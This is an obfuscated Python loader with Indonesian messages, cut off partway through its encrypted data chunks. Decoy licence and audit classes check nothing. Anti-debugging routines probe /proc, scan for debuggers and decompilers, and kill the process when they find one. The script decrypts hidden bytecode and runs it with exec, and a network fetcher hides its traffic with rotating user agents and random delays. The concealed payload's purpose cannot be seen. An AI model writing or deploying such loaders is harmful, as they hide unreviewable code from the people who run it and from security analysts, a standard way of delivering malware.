import os as _os,sys as _sys,base64 as _b64,subprocess as _sp
import hashlib as _hl,hmac as _hm,lzma as _lx,gc as _gc
import builtins as _bi,random as _rd,struct as _st
def _yoibroo21(_h,_c,_k):
 _e=bytes.fromhex(_h)
 return bytes(_a^_b for _a,_b in zip(_e,(_k*(len(_e)//len(_k)+1))[:len(_e)])).decode()
def _protectedbro71(_h):return _yoibroo21(_h,"rt",_pk_rt)
def _vaultshift41(_h):return _yoibroo21(_h,"sec",_pk_sec)
def _bitreaper16(_h):return _yoibroo21(_h,"sys",_pk_sys)
_pk_rt=_pk_sec=_pk_sys=b"\x00"*16
not any(_v in _sys.version for _v in ['3.12', '3.13', '3.14']) and (print('Python version tidak cocok, install 3.12 / 3.13 / 3.14'),_sys.exit(1))
_msalt=bytes.fromhex('9e961c9a4054aff8ba78127368701d49eea516196cc97c02eb1125620226852f')
class _LicMgr:
 def __init__(self,k,v):self.key=k;self._v=v;self._tok=None
 def _hash(self):
  import hashlib
  return hashlib.sha256((self.key+self._v).encode()).hexdigest()
 def issue(self):self._tok=self._hash()[:16];return self
 def validate(self):return bool(self._tok) and len(self._tok)==16
class _LicValidator:
 def __init__(self,m):self._m=m
 def run(self):return self._m.issue().validate()
_lic_sys=_LicValidator(_LicMgr(__import__("platform").node(),"prot_v2"))
_lic_ok=_lic_sys.run()
class _TokCache:
 _store={}
 @classmethod
 def set(cls,k,v,ttl=3600):
  import time;cls._store[k]=(v,time.time()+ttl)
 @classmethod
 def get(cls,k):
  import time;e=cls._store.get(k)
  if e and time.time()<e[1]:return e[0]
  cls._store.pop(k,None);return None
_TokCache.set("sess",__import__("hashlib").md5(str(_lic_ok).encode()).hexdigest(),7200)
_sess_ok=_TokCache.get("sess") is not None
class _CfgLoader:
 _d={"mode":"secure","level":3,"retry":2}
 def __init__(self):self._c=dict(self._d)
 def get(self,k,d=None):return self._c.get(k,d)
 def merge(self,u):self._c.update({k:v for k,v in u.items() if k in self._d})
 def fp(self):
  import hashlib,json
  return hashlib.sha256(json.dumps(self._c,sort_keys=True).encode()).hexdigest()[:8]
_cfg=_CfgLoader()
_cfg.merge({"level":3 if _lic_ok else 1})
_cfg_fp=_cfg.fp()
class _AuditLog:
 _buf=[]
 @classmethod
 def log(cls,ev,ok):
  import time;cls._buf.append({"t":int(time.time()),"ev":ev,"ok":ok})
  if len(cls._buf)>32:cls._buf=cls._buf[-32:]
 @classmethod
 def ok_count(cls):return sum(1 for e in cls._buf if e["ok"])
_AuditLog.log("lic",_lic_ok)
_AuditLog.log("sess",_sess_ok)
_audit_pass=_AuditLog.ok_count()>=1
class _IntegrityCheck:
 @staticmethod
 def sign(data):
  import hashlib
  return hashlib.sha256(str(data).encode()).hexdigest()[:12]
 @staticmethod
 def verify(data,sig):
  import hashlib
  return hashlib.sha256(str(data).encode()).hexdigest()[:12]==sig
_ic_sig=_IntegrityCheck.sign(_cfg_fp)
_ic_ok=_IntegrityCheck.verify(_cfg_fp,_ic_sig)
class _RateLimit:
 _hits={}
 @classmethod
 def check(cls,k,limit=5,window=60):
  import time;_n=time.time();_h=cls._hits.get(k,[])
  _h=[_t for _t in _h if _n-_t<window];_h.append(_n);cls._hits[k]=_h
  return len(_h)<=limit
_rl_ok=_RateLimit.check("auth") and _lic_ok
def _layerthree75(_k,_l):
 _o=bytearray()
 _c=0
 while len(_o)<_l:
  _o+=_hl.sha256(_k+_st.pack(">Q",_c)).digest()
  _c+=1
 return bytes(_o[:_l])
def _blackmirror66(_d,_k,_n,_mk,_sid):
 _ek=_hl.sha256(_k+_n+_sid).digest()
 _exp=_hm.new(_k,_sid+_n+_d,_hl.sha256).digest()
 _macok=_exp==bytes.fromhex(_mk)
 if _os.environ.get("OBF_DEBUG","0")=="1": print(_protectedbro71('6d3e37bd17196af67b9a43d7052d029f0c'), _sid, "OK" if _macok else "FAIL")
 if not _macok:
  if _os.environ.get("OBF_DEBUG","0")=="1": print(_protectedbro71('6d3e37bd17196af6419858c642122aa85709528c2e3143f66f974bc249406b91773952922b2d5ab77c95448a094027b557175f9b2b3f5af66c934bd1440422af5f40'), _sid)
  _sys.exit(4)
 _ks=bytearray(_layerthree75(_ek,len(_d)))
 _dec=bytearray(_a^_b for _a,_b in zip(_d,_ks))
 try:
  import ctypes as _cw
  _cw.memset((_cw.c_char*len(_ks)).from_buffer(_ks),0,len(_ks))
 except:
  for _p in [0xFF,0x00,0xAA]:
   for _i in range(len(_ks)):_ks[_i]=_p
 del _ks,_ek,_exp;_gc.collect()
 return bytes(_dec)
def _cobaajadulu90():
 _o=bytearray()
 _o+=bytes.fromhex('c9e6c35d2827293f')
 _o+=bytes.fromhex('9b45bd749c19f74b')
 _o+=_b64.b64decode('+xPdtbnmQU0=')
 _o+=_b64.b85decode('tUXAdqB++I')
 return bytes(_o)
_layerone45=[bytes.fromhex(_s) for _s in ['6a9a0fdd12248e2880d03bfb99dd820bf8fec242b6c4b5815e676cf7519ad1ba','7eeefd8e93625c4f845b1cd5134199e171b6615a4da806800223c3d30ea69935']]
_stg_lbl=['s0', 's1']
_siapasih54=bytearray(_cobaajadulu90())
_coreshift28=bytes(_siapasih54)
for _ki,_ks in enumerate(_layerone45):
 _coreshift28=_hm.new(_coreshift28,_ks+_stg_lbl[_ki].encode(),_hl.sha256).digest()
_siapasih54=bytearray(_coreshift28)
del _coreshift28
_pk_rt =_hm.new(bytes(_siapasih54),b"pool_rt", _hl.sha256).digest()[:16]
_pk_sec=_hm.new(bytes(_siapasih54),b"pool_sec",_hl.sha256).digest()[:16]
_pk_sys=_hm.new(bytes(_siapasih54),b"pool_sys",_hl.sha256).digest()[:16]
_khok=_hm.new(bytes(_siapasih54),bytes(_siapasih54),_hl.sha256).hexdigest()=='f2c1a8468adc1eb39bc3331414cf1b7e2894e97f87c242d5476f3ef0554bae1a'
if _os.environ.get("OBF_DEBUG","0")=="1": print(_protectedbro71('6d3e37bd17196af6639355c04d012ab2160c178d2b384eec'), "OK" if _khok else "FAIL")
not _khok and (print("[ ERROR ] Verifikasi build gagal (key mismatch)."),_sys.exit(3))
_jangandibongkar97=bytearray(_hm.new(bytes(_siapasih54),b"build_key",_hl.sha256).digest())
if _os.environ.get("OBF_DEBUG", "0") == "1":
 import faulthandler as _fh; _fh.enable()
 print("="*55)
 print(_protectedbro71('6d3e37bd17196af647b46af67623028879285289757007f6ea76b8836129029b783521ab0b1d179b47b269'))
 print(_protectedbro71('6d3e37bd17196af66e9759cf510822b25216178d623f5ca261900c41a5f463af531d149e373243f6699d4dcd051426ae1b0e009e213b'))
 print("="*55)
 import platform as _plat
 print(_protectedbro71('6d3e37bd17196af6588f58cb4a0e79'), _sys.version.split()[0])
 print(_protectedbro71('6d3e37bd17196af6589a4dd7430f31b10c'), _plat.machine(), _plat.system())
 print(_protectedbro71('6d3e37bd17196af649844fcb1f'), _plat.architecture()[0])
 print("="*55)
 print(_protectedbro71('6d3e30b81f7e6ce727cf71836628069f7d2a3db60c0a0df6419b5ccc571463fa160c178d313758b8289544c6460b633eb6ee52b009'))
_wraithcore45=[]
def _nullweave94():
 global _wraithcore45
 import builtins as _bx,types as _tx
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 _orig = _bx.__dict__.get("exec")
 if _DEBUG: print(_protectedbro71('6d3e37bd17196af66d8e49c005143aac5340'), type(_orig))
 _ok = isinstance(_orig,_tx.BuiltinFunctionType)
 _wraithcore45.append("EXECOK" if _ok else "EXECBAD")
 if _DEBUG: print(_protectedbro71('6d3e37bd17196af66d8e49c01f'), "OK" if _ok else "FAIL (diam-diam direkam)")
def _phantomkey12():
 global _wraithcore45
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 _trace_ok = True
 try:
  _trace = _sys.gettrace()
  if _DEBUG: print(_protectedbro71('6d3e37bd17196af66f9358d7570120b90c'), _trace)
  _trace_ok = _trace is None
 except Exception as _e:
  if _DEBUG: print(_protectedbro71('6d3e37bd17196af66f9358d7570120b9163f2abc070e639f47b816'), _e)
  _trace_ok = False
 _wraithcore45.append("TRACEOK" if _trace_ok else "TRACEBAD")
 if _DEBUG: print(_protectedbro71('6d3e37bd17196af66f9358d7570120b90c'), "OK" if _trace_ok else "FAIL (diam-diam direkam)")
 _bm=["pydevd","debugpy","bdb","pdb","rpdb","thxyzz404","pycdc","decompyle3","uncompyle6"]
 _mod_ok = True
 try:
  _found = [m for m in _bm if m in _sys.modules]
  if _DEBUG: print(_protectedbro71('6d3e37bd17196af6659948d6490530e6'), _found if _found else "OK")
  _mod_ok = not _found
 except Exception as _e:
  if _DEBUG: print(_protectedbro71('6d3e37bd17196af6659948d6490530fc732231ba120a7e9946cc'), _e)
  _mod_ok = False
 _wraithcore45.append("MODOK" if _mod_ok else "MODBAD")
 if _DEBUG: print(_protectedbro71('6d3e37bd17196af6659948d6490530e6'), "OK" if _mod_ok else "FAIL (diam-diam direkam)")
 if _DEBUG and "EXECOK" not in _wraithcore45: print(_protectedbro71('6d3e37bd17196af6619858c642122aa84f5a33c56218769f44d604c74c012ef152131392623a5ea46d9d4dce0c'))
def _mauapacil70():
 global _wraithcore45
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 _req_ok = True
 try:
  import requests as _rq,types as _tq,inspect as _ins
  _m=_rq.sessions.Session.request
  if isinstance(_m,_tq.FunctionType):
   _s=_ins.getfile(_m);_rf=_ins.getfile(_rq.sessions.Session)
   _req_ok = (_s==_rf)
  if _DEBUG: print(_protectedbro71('6d3e37bd17196af67a935dd6401337af0c'), "OK" if _req_ok else "FAIL (diam-diam direkam)")
 except Exception as _e:
  if _DEBUG: print(_protectedbro71('6d3e37bd17196af67a935dd6401337af163f2abc070e639f47b816'), _e)
  _req_ok = False
 _wraithcore45.append("REQOK" if _req_ok else "REQBAD")
 _http_ok = True
 try:
  import urllib.request as _uq,http.client as _hcq,types as _tq2,inspect as _ins2
  for _fn,_owner,_label in ((_uq.urlopen,_uq,"urllib.urlopen"),(_hcq.HTTPConnection.request,_hcq.HTTPConnection,"http.client"),(_hcq.HTTPSConnection.request,_hcq.HTTPSConnection,"https.client")):
   if isinstance(_fn,_tq2.FunctionType):
    _s2=_ins2.getfile(_fn);_of=_ins2.getfile(_owner)
    if _s2!=_of:
     _http_ok = False
     if _DEBUG: print(_protectedbro71('6d3e37bd17196af6609943c8051426ae521f069a292d5ef6789748c21f'), _label)
  if _DEBUG and _http_ok: print(_protectedbro71('6d3e37bd17196af67d8440cf4c026cb4420e02d121325eb3668216836a2b'))
 except Exception as _e:
  if _DEBUG: print(_protectedbro71('6d3e37bd17196af67d8440cf4c026cb4420e02d121325eb366820ce67d23068c62333db178'), _e)
  _http_ok = False
 _wraithcore45.append("HTTPOK" if _http_ok else "HTTPBAD")
 if _DEBUG and ("TRACEOK" not in _wraithcore45 or "MODOK" not in _wraithcore45): print(_protectedbro71('6d3e37bd17196af6619858c642122aa84f5a30c56218769f44d604c74c012ef152131392623a5ea46d9d4dce0c'))
_driftkey32=_hl.sha256(__import__("json").dumps([[str(x) for x in _nullweave94.__code__.co_consts],list(_nullweave94.__code__.co_names),list(_nullweave94.__code__.co_varnames)],sort_keys=True).encode()).hexdigest()
_ngocuyen23=_hl.sha256(__import__("json").dumps([[str(x) for x in _phantomkey12.__code__.co_consts],list(_phantomkey12.__code__.co_names),list(_phantomkey12.__code__.co_varnames)],sort_keys=True).encode()).hexdigest()
_aduhbang31=_hl.sha256(__import__("json").dumps([[str(x) for x in _mauapacil70.__code__.co_consts],list(_mauapacil70.__code__.co_names),list(_mauapacil70.__code__.co_varnames)],sort_keys=True).encode()).hexdigest()
if _os.environ.get("OBF_DEBUG","0")=="1": print(_protectedbro71('6d3e30b81f7e6ce427cf71836628069f7d2a3db60c0a0df65b825eca4b0763ac59151edf647e5eb87c934bd14c143afc5512179c292d17b26d9045cd4004633eb6ee52b009'))
def _deepvault64(_bk):
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 try:
  _wraithcore45.append(_driftkey32)
  _wraithcore45.append(_ngocuyen23)
  _wraithcore45.append(_aduhbang31)
 except Exception:
  _wraithcore45.append("SELFHASH_ERR")
 if _DEBUG: print(_protectedbro71('6d3e37bd17196af66b9e49c04e092dbb16131c8b273945bf7c8f0cc4570133b418545c'))
 _fps = bytes.fromhex('8b2275eaa2cbc016064f397040ec1d68')
 _fpb = "|".join(_wraithcore45).encode()
 if _DEBUG: print(_protectedbro71('6d3e37bd17196af66e9f42c4401233ae5f1406df6a2a52a465975fd64e4030b95a1c5f97232d5fff32'), _fpb[:60])
 if _DEBUG and _fpb != b'EXECOK|TRACEOK|MODOK|REQOK|HTTPOK|37ffe8e7b95f3b5c6a1c00d39afdae1d6fdd8f0e2f83d834563a437ad2206456|eb3402e8805b218d6dcad52912494fd61118ff4b189d9ca23b8a929a8e2079fc|a46b73c334692bafa671b66806cafa79c46370249dc3ae108ebaaf00ca2fe994': print(_protectedbro71('6d3e37bd17196af66e9f42c4401233ae5f1406df0f17649b49a26feb054d7dfc531c149a212a5ea06dd647c65c4022b75714528c233256be24d648c6460f3afc57111391623a5ea6699d4dca'))
 _proof = _hm.new(_fps, _fpb, _hl.sha256).digest()
 _ebk = _hm.new(bytes(_bk), _proof, _hl.sha256).digest()
 if _DEBUG: print(_protectedbro71('6d3e37bd17196af66d904ac646142aaa535a199a3b7e53b37a9f5ac641406bb1431415942b3017b46d984dd109402ea9581d19962c7e43bf6c97478a'))
 return bytearray(_ebk)
def _coreblind87(_obj,_ns):
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 if _DEBUG: print(_protectedbro71('6d3e37bd17196af64d8e49c050142ab2515a029e3b3258b76cd8028d'))
 try:
  if _DEBUG:
   print(_protectedbro71('6d3e37bd17196af657994ec905143aac5340'), type(_obj))
   print(_protectedbro71('6d3e37bd17196af657994ec905042aae0c'), [x for x in dir(_obj) if not x.startswith("_")][:10])
   print(_protectedbro71('6d3e37bd17196af657994ec90b3f1cbf5a1b018c1d010d'), _obj.__class__)
   _ccn=_vaultshift41('6b8f5b1ef0e4fb7d49')
   if hasattr(_obj, _ccn):
    print(_protectedbro71('6d3e37bd17196af66b9973c04a0e30a84540'), getattr(_obj,_ccn))
    print(_protectedbro71('6d3e37bd17196af66b9973cd440d26af0c'), _obj.co_names)
    print(_protectedbro71('6d3e37bd17196af66b9973c54c0c26b2571717c5'), _obj.co_filename)
    print(_protectedbro71('6d3e37bd17196af66b9973cd440d26e6'), _obj.co_name)
    print(_protectedbro71('6d3e37bd17196af66b9973c04a0426fc5e1f0ac5'), _obj.co_code.hex()[:100])
  _ns.setdefault("__builtins__", __import__("builtins"))
  _ns.setdefault("__name__", "__main__")
  _ns.setdefault("__file__", __file__)
  exec(_obj, _ns)
  if _DEBUG: print(_protectedbro71('6d3e37bd17196af66d8e49c01f400c97'))
  _sys.stdout.flush()
  import sys
  if _DEBUG: print(_protectedbro71('6d3e37bd17196af67b8248cc501463ba5a0f0197273a'))
 except Exception as _e:
  if _DEBUG: print(_protectedbro71('6d3e37bd17196af66d8e49c005251b9f732a26b60d100d'), _e)
  import traceback; traceback.print_exc()
  _sys.exit(2)
 try: del _obj,_ns
 except: pass
 _gc.collect()
def _vaultlock23():
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 _results = []
 _clean = True
 try:
  _trace = _sys.gettrace()
  if _DEBUG: _results.append((_protectedbro71('713f26ab101f749332'), _trace))
  if _trace is not None:
   if _DEBUG: _results.append((_protectedbro71('713f26ab101f749332'), "FAIL"))
   _clean = False
 except Exception as _e:
  if _DEBUG: _results.append((_protectedbro71('713f26ab101f749328b374e060301795793448'), _e))
  _clean = False
 try:
  _r=_sp.run(["cat","/proc/self/status"],capture_output=True,text=True,timeout=2)
  _tracerpid = 0
  for _ln in _r.stdout.splitlines():
   if _vaultshift41('5c92651efaf8d8605e') in _ln:
    _tracerpid = int(_ln.split(":")[-1].strip())
    break
  if _DEBUG: _results.append((_protectedbro71('622833bc070c679f4ccc'), _tracerpid))
  if _tracerpid != 0:
   if _DEBUG: _results.append((_protectedbro71('622833bc070c679f4ccc'), "FAIL"))
   _clean = False
 except Exception as _e:
  if _DEBUG: _results.append((_protectedbro71('622833bc070c679f4cd669fb662513887f353cc5'), _e))
 try:
  _r=_sp.run(["cat","/proc/self/maps"],capture_output=True,text=True,timeout=2)
  _bad=["frida","gdb","lldb","r2pipe","radare","pydevd","debugpy"]
  _found = [b for b in _bad if b in _r.stdout.lower()]
  if _DEBUG: _results.append((_protectedbro71('7b3b22ac78'), _found if _found else "OK"))
  if _found:
   if _DEBUG: _results.append((_protectedbro71('7b3b22ac78'), "FAIL"))
   _clean = False
 except Exception as _e:
  if _DEBUG: _results.append((_protectedbro71('7b3b22ac621b6f954da678ea6a2e79'), _e))
 try:
  _found = False
  for _fd in _os.listdir("/proc/self/fd"):
   try:
    _link = _os.readlink(f"/proc/self/fd/{_fd}")
    if _vaultshift41('6e926d19fe') in _link.lower():
     _found = True; break
   except: pass
  if _DEBUG: _results.append((_protectedbro71('703e48'), "FOUND" if _found else "OK"))
  if _found:
   if _DEBUG: _results.append((_protectedbro71('703e48'), "FAIL"))
   _clean = False
 except Exception as _e:
  if _DEBUG: _results.append((_protectedbro71('703e52ba1a1d72865cbf63ed1f'), _e))
 if _DEBUG:
  print("="*55)
  print(_protectedbro71('6d3e37bd17196af649b878ea0824069e633d52ad1710639f45b30cf160331690622948'))
  for _rl,_rv in _results: print(f"  ", _rl, _rv)
  print("="*55)
 return _clean
def _byteflux18():
 import time as _tm,threading as _th,builtins as _bx,types as _tx
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 while True:
  try:
   _tm.sleep(_rd.uniform(2,5))
   try:
    if _sys.gettrace() is not None:
     if _DEBUG: print(_protectedbro71('6d3e37bd17196a8d45b962ea712f1181161d178b362c56b56dd66ae26c2c6ffc421f00922b3056a261984b'))
     _os._exit(7)
   except Exception: pass
   try:
    _r=_sp.run(["cat","/proc/self/status"],capture_output=True,text=True,timeout=2)
    for _ln in _r.stdout.splitlines():
     if _vaultshift41('5c92651efaf8d8605e') in _ln and int(_ln.split(":")[-1].strip())!=0:
      if _DEBUG: print(_protectedbro71('6d3e37bd17196a8d45b962ea712f1181162e009e213b458661920ce564290ff0160e178d2f3759b77c9f42c4'))
      _os._exit(7)
   except Exception: pass
   try:
    _bm=["pydevd","debugpy","bdb","pdb","rpdb","frida","thxyzz404"]
    if any(_m in _sys.modules for _m in _bm):
     if _DEBUG: print(_protectedbro71('6d3e37bd17196a8d45b962ea712f118116171d9b373252f64eb765ef094037b944171b91232a5eb86f'))
     _os._exit(7)
   except Exception: pass
   try:
    if not isinstance(_bx.__dict__.get("exec"),_tx.BuiltinFunctionType):
     if _DEBUG: print(_protectedbro71('6d3e37bd17196a8d45b962ea712f1181161f0a9a217e5fb9679d0ce564290ff0160e178d2f3759b77c9f42c4'))
     _os._exit(7)
   except Exception: pass
   if _DEBUG: print(_protectedbro71('6d3e37bd17196a8d45b962ea712f1181160e1b9c297e789d'))
  except SystemExit: raise
  except Exception: pass
def _hayolodecoder57(_t):
 import time as _tm
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 while True:
  _tm.sleep(_rd.uniform(3,6))
  if not _t.is_alive():
   if _DEBUG: print(_protectedbro71('6d3e37bd17196a8d5fb778e06d240c9b6b5a1f902c3743b97ad658cb570522b81617138b2b7217a26d8441ca4b0137b5581d'))
   _os._exit(7)
def _rawpayload23():
 import threading as _th
 _t1=_th.Thread(target=_byteflux18,daemon=True); _t1.start()
 _t2=_th.Thread(target=_hayolodecoder57,args=(_t1,),daemon=True); _t2.start()
def _udahsabar16(_b):
 try:
  import ctypes as _cw
  _cw.memset((_cw.c_char*len(_b)).from_buffer(_b),0,len(_b))
 except:pass
 for _p in [0xFF,0x00,0xAA,0x55,0x00]:
  for _i in range(len(_b)):_b[_i]=_p
 _gc.collect()
def _nullgate59(_url):
 import urllib.request as _ur,ssl as _sl,random as _rr,time as _tm
 _ctx=_sl.create_default_context()
 _ctx.verify_mode=_sl.CERT_REQUIRED
 _ctx.check_hostname=True
 try:_ctx.minimum_version=_sl.TLSVersion.TLSv1_2
 except:pass
 try:_ctx.set_ciphers("ECDH+AESGCM:ECDH+CHACHA20:DHE+AESGCM:!aNULL:!eNULL:!MD5:!RC4")
 except:pass
 _uas=['Mozilla/5.0 (Linux; Android 12; POCOPHONE F1) AppleWebKit/537.36 Chrome/120.0.0.0 Mobile Safari/537.36', 'Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 Chrome/122.0.0.0 Mobile Safari/537.36', 'Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 Chrome/124.0.0.0 Mobile Safari/537.36', 'Mozilla/5.0 (Linux; Android 14; Redmi Note 13) AppleWebKit/537.36 Chrome/123.0.0.0 Mobile Safari/537.36']
 _ua=_rr.choice(_uas)
 _jit=_rr.uniform(0.2,1.5);_tm.sleep(_jit)
 _hdrs=[("User-Agent",_ua),("Accept","text/plain,*/*;q=0.9"),
  ("Accept-Language","id-ID,id;q=0.9"),("Connection","keep-alive"),("Cache-Control","no-cache")]
 _rr.shuffle(_hdrs)
 _req=_ur.Request(_url)
 for _hn,_hv in _hdrs:_req.add_header(_hn,_hv)
 try:
  with _ur.urlopen(_req,context=_ctx,timeout=15) as _resp:return _resp.read()
 except Exception:return None
def _ngapainbro65(_d,_p):
 _t=_d[_p];_p+=1
 if _t==0:return None,_p
 if _t==1:return True,_p
 if _t==2:return False,_p
 if _t==3:return _st.unpack_from(">q",_d,_p)[0],_p+8
 if _t==4:return _st.unpack_from(">d",_d,_p)[0],_p+8
 if _t==5:
  r,i=_st.unpack_from(">dd",_d,_p);return complex(r,i),_p+16
 if _t==6:
  _n=_st.unpack_from(">I",_d,_p)[0];_p+=4
  return _d[_p:_p+_n].decode(),_p+_n
 if _t==7:
  _n=_st.unpack_from(">I",_d,_p)[0];_p+=4
  return bytes(_d[_p:_p+_n]),_p+_n
 if _t==8:
  _n=_st.unpack_from(">I",_d,_p)[0];_p+=4
  _it=[]
  for _ in range(_n):
   _v,_p=_ngapainbro65(_d,_p);_it.append(_v)
  return tuple(_it),_p
 if _t==9:
  _n=_st.unpack_from(">I",_d,_p)[0];_p+=4
  _it=[]
  for _ in range(_n):
   _v,_p=_ngapainbro65(_d,_p);_it.append(_v)
  return frozenset(_it),_p
 if _t==10:
  _co,_p=_kagakbisa43(_d,_p);return _co,_p
 if _t==11:
  _n=_st.unpack_from(">I",_d,_p)[0];_p+=4
  _sid=_d[_p:_p+_n].decode();_p+=_n
  return _voidwalker43(_sid),_p
 return None,_p
def _dstr(_d,_p):
 _n=_st.unpack_from(">I",_d,_p)[0];_p+=4
 return _d[_p:_p+_n].decode(),_p+_n
def _dstup(_d,_p):
 _n=_st.unpack_from(">I",_d,_p)[0];_p+=4
 _it=[]
 for _ in range(_n):
  _s,_p=_dstr(_d,_p);_it.append(_s)
 return tuple(_it),_p
def _kagakbisa43(_d,_p):
 import types as _tp
 _ac,_pc,_kc,_nl,_ss,_fl,_fl1=_st.unpack_from(">iiiiiii",_d,_p);_p+=28
 _cn=_st.unpack_from(">I",_d,_p)[0];_p+=4
 _cs=bytes(_d[_p:_p+_cn]);_p+=_cn
 _ln=_st.unpack_from(">I",_d,_p)[0];_p+=4
 _lt=bytes(_d[_p:_p+_ln]);_p+=_ln
 _en=_st.unpack_from(">I",_d,_p)[0];_p+=4
 _et=bytes(_d[_p:_p+_en]);_p+=_en
 _nm,_p=_dstup(_d,_p)
 _vn,_p=_dstup(_d,_p)
 _fv,_p=_dstup(_d,_p)
 _cv,_p=_dstup(_d,_p)
 _fn,_p=_dstr(_d,_p)
 _na,_p=_dstr(_d,_p)
 _qn,_p=_dstr(_d,_p)
 _nco=_st.unpack_from(">I",_d,_p)[0];_p+=4
 _co_list=[]
 for _ in range(_nco):
  _v,_p=_ngapainbro65(_d,_p);_co_list.append(_v)
 try:
  def _tmpl(): pass
  _kw=dict(co_argcount=_ac,co_posonlyargcount=_pc,co_kwonlyargcount=_kc,
   co_nlocals=_nl,co_stacksize=_ss,co_flags=_fl,co_firstlineno=_fl1,
   co_consts=tuple(_co_list),co_names=_nm,co_varnames=_vn,
   co_freevars=_fv,co_cellvars=_cv,co_filename=_fn,co_name=_na)
  try: _kw["co_qualname"]=_qn
  except: pass
  try: _kw["co_linetable"]=_lt
  except: pass
  try: _kw["co_exceptiontable"]=_et
  except: pass
  try: _kw["co_code"]=_cs
  except: pass
  _obj=_tmpl.__code__.replace(**_kw)
 except Exception:
  _obj=_tp.CodeType(_ac,_pc,_kc,_nl,_ss,_fl,_cs,tuple(_co_list),_nm,_vn,_fn,_na,_qn,_fl1,_lt,_et,_fv,_cv)
 _co_list.clear();del _co_list,_cs,_lt,_et;_gc.collect()
 return _obj,_p
def _voidwalker43(_sid):
 _sl_db={'f0d4c7f42d886350': {'chunks': ['`*S-Z#|>dti?6hLtI4!sbzik~xirzy$?MQT_`Ksn10gDO3999LBU1*{Fayw1;~R}l{&TveHu', '}MeaPwwTqa#a$yaP&YN?zqeR10|#*iocSDORNMaKR<mZlp8s9b99`r-72D*ko1Ul7iGl2ygE', 'riOrw@&OectSssz^Bg0*^8{$h=&8Wy|TcG&HDKHENaz~uW0dx7VPj;O>uLxU8?CE{v^X_Z=)', '`cv}-cxw1{#4r-1f02agEh~Lv1g9`n)tgM(<Et)@3n~dk_HE-$3o=?N#HleI?cc!+aD)W;L;', 'AvEokf`FHnmZmWy`3#SLZ7lmWiMNB4{s)TLVs@v2~=s|A<EWSFMI?BF?x?F`!`vUpKGDXnNE', 'u(~<w)8Hy};);b^9Uy}>f#!q_NO^8lNB~L>QrVJltU=Q@ISJXRj_)MlQ1qy9`Joc49Dkz6XK', '`)ra&SXTU{rP9-NLxkS1VE;3yvy?PbaM~L{NOhUMpie`mod!Y9+&Qx**>|G%Yilj?v&9zs^M', ')@k)sYxJn(dz7@mUOkf^C@BAf*LEbK@U1{hHrd+lU|MqbJ*+VmsgZoRjkL1=P99z?!fk1fxM', 'VqUZI&(rC;_aAl`3)^vcahHoeykeq;>8@3;EbxppQneH!O+h&2E`XZs`>E5yY>P6'], 'nonce': 'fa79ec509135496704632334c0643cf8', 'mac': 'a64f1c67a22c1d771a8ee68b54a1ad478abb5c6027004bf7dabb3119a62698eb', 'salt': 'd80c58d78c8c8a82530598a8e55e1a7f', 'parent': 'b33c13018c55631b', 'nested': []}, '1e459791274c7ce7': {'chunks': ['lOoQDmAYu7vw9>p^jEK4S|H}cw{!7^wDKkqJArvlM<e1UAk=P{WdY&AioCpDcJehdY^0QJA8', '43SwN^2aozGc|W|5ineb+V>`I{Ov--Cz3T*d!lXLrx@DD*H8YoFNiurjBI)5yOaGUc&}h}Xs', '$bzLRy+PYtRZh(+asz*x*A9;UFt9Xf1h#EEa{QKVo4>6zn@BXnaw3v}m^GxQ+pvw$W6zqyqJ', '328W_AAuHOS6PP=y`nVK$BF+Vs_q308(P9m?;5VJk!k-`C0-{+~q5ENaK4#$X*l>;*x^Q!mZ', 'drlMG^h;_t(}zrg!5-~Rf{IokRQKeQuCo;UX)Ujrn#;d^L_p-J0gWL9Z*Yb2U{=qxCDKWZy7', 'qG!(2bAf8g|6{y2o6zri1lyVJgH&g?lzNBTd83<21XHC39gtp11-5>&kgcXyd2))nX56kAUy', 'F0qu3)(x)spQw-Or12t@MO`krz9@Tx?Xq_VgN-<g*M`c6pF&f<Fqbp*4ds|HP*>a*Y(M$q>W', 'Vo{K^X1uK=QBlL_nT8)8kW@oERnU#SaRhgl=cJd(U?{Lv;C|zIo0>?RlImpWv3vo^Hf)?ILI', '`(BVRyqpzPiwu-#rl+yXa3qkSN|crnK1<)ykNa*3=RT<(29Q+u9GySZBVp7q#M)WW+{22GuK', 'E2729jEsfoB**|tgjsAuCG=;xNQfM2TotC!G(`ZYk0A6~!X4hlzW3OWUn<zqjk7Whnf798}Z', '|0+71jpG9Emd1sqbJB~-wuVsti(V|_$CX#X5*cokjT80{s(7s85QDgAqZUIX2KVUDK;zjjvV', 'hB7RJVXwgZYcD!whpOz%r?!y`a+A>M@&Xp5)b<^g}pM5f(~~m=3=k@Hp&jzc<u8!E5DFA)2$', '(-XO+7XDP=w!6f5;2`II-=5^fXziZ8k6^GXLygPGy#D-sw7zYDw*d<VDft+#QA!5D^K#vt%?', 'no^mcb7S*i!ShXe;%j2r|>G*biG#j5J%b!{z_>?0FtX?6DM=|ucww)B$0H^zcxu(MCAx_Bs3', 'Byj>|q?ko(0h5Z{i<YXJO|^48-_ZliU6nS5L8sLIu|5qfdXw?Zyada?EdQk#zYwOPp|d(J+r', 'P%FXL%?wd)J!^!!B2_rmiI;SWMeS;-1YxWYX1vuUA7PMhqn>s!a9F~lk4*xdQ7+?5tNg-!1!', 'Kj{m`wva(GgirdXXM2OhFx>j6EJ=^t3wJ?$WwLf_Q92!E!`{;NbXT2QUzVxf160d2;FP9NvI', '2sb4@3q=j7)-k9F;ck!DS?+F{8YkF80=PX2|m__$cxB7lTg-X6_aZ6|0e67277vqut`2Ec>H', 'IA6xI#nomYAA<1n?FLJP@K$Xl`pe1KjG2$Xp^4R#XEU0$E;|OlhF!ZyGdV^wd`E=j_p3?+k1', 'UQ9RwcA8|e$DYfQL3xf9}kpo@-?ajI>6>{hoQD-<_ktH5kp7fo?^+j+ctCJgjaJh}~)cGE8G', '47=@zh7qsG0#q%(SC1|Y(Nolavvl`ps0++JV%nP2XX-A9k(Px75dg+zi%QVz5^_vaR#B4@GM', 